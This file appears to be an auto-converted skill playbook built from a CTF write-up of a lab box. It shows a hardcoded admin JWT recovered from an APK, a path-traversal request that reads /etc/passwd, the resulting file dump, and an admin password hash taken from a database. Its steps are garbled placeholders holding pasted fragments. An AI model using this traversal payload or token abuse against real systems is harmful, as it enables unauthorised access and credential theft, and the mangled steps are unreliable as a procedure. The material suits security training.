---
id: challenge-redirecting-89e540
name: Redirecting...
description: Public ctf 11 write-up for Redirecting....
category: misc
triggers: [redirecting..., encoding, ctf 11]
tools: [burpsuite, curl, python, file, jadx]
artifacts: [.db]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-a8125c9a91bf
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Redirecting...

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-a8125c9a91bf.json` (`TECH-AC4714FB572F76D9`)
**Source validation:** `imported`

## When to use

- Redirecting...
- encoding
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output. Documented artifact: new OkHttpClient().newCall(new Request.Builder().url("http://mywalletv1.instant.htb/api/v1/view/profile").addHeader("Authorization", "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6MSwicm9sZSI6IkFkbWluIiwid2FsSWQiOiJmMGVjYTZlNS03ODNhLTQ3MWQtOWQ4Zi0wMTYyY2JjOTAwZGIiLCJleHAiOjMzMjU5MzAzNjU2fQ.v0qyyAqDSgyoNFHU7MgRQcDA0Bw99_8AEXKGtWZ6rYA").build()).enqueue(new Callback() { // from class: com.instantlabs.instant.AdminActivities.1 static final /* synthetic */ boolean $assertionsDisabled = false; an admin JWT token hardcoded into the apk,and a sub-domain: mywalletv1.instant.htb

### 2. Documented command 2

Run the documented command 2 and inspect its output. Documented artifact: xml version="1.0" encoding="utf-8"? mywalletv1.instant.htb swagger-ui.instant.htb

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: GET /api/v1/admin/read/log?log_file_name=..%2F..%2F..%2F..%2F..%2F..%2F..%2Fetc%2Fpasswd HTTP/1.1 Host: swagger-ui.instant.htb User-Agent: Mozilla/5.0 (X11; Linux aarch64; rv:109.0) Gecko/20100101 Firefox/115.0 Accept: application/json Authorization=<REDACTED_SECRET> Accept-Language: en-US,en;q=0.5 Accept-Encoding: gzip, deflate, br Referer: http://swagger-ui.instant.htb/apidocs/ DNT: 1 Connection: close

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: "root:x:0:0:root:/root:/bin/bash\n","daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n","bin:x:2:2:bin:/bin:/usr/sbin/nologin\n", ......... ......... ....... ..... ... .. . "usbmux:x:103:46:usbmux daemon,,,:/var/lib/usbmux:/usr/sbin/nologin\n","sshd:x:104:65534::/run/sshd:/usr/sbin/nologin\n","shirohige:x:1001:1002:White Beard:/home/shirohige:/bin/bash\n","_laurel:x:999:990::/var/log/laurel:/bin/false\n"

### 5. Documented command 5

Run the documented command 5 and inspect its output. Documented artifact: shirohige@instant:~$ curl 127.0.0.1:8808 html Redirecting... You should be redirected automatically to the target URL: [/apidocs](/apidocs). If not, click the link. shirohige@instant:~$ curl 127.0.0.1:8888 html 404 Not Found Not Found The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.

### 6. Documented command 6

Run the documented command 6 and inspect its output. Documented artifact: Found /home/shirohige/projects/mywallet/Instant-Api/mywallet/instance/instant.db Found /var/lib/PackageKit/transactions.db 1, instantAdmin, admin@instant.htb, f0eca6e5-783a-471d-9d8f-0162cbc900db, pbkdf2:sha256:600000$I5bFyb0ZzD69pNX8$e9e4ea5c280e0766612295ab9bff32e5fa1de8f6cbb6586fab7ab7bc762bd978, 2024-07-23 00:20:52.529887, 87348, Admin, active

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
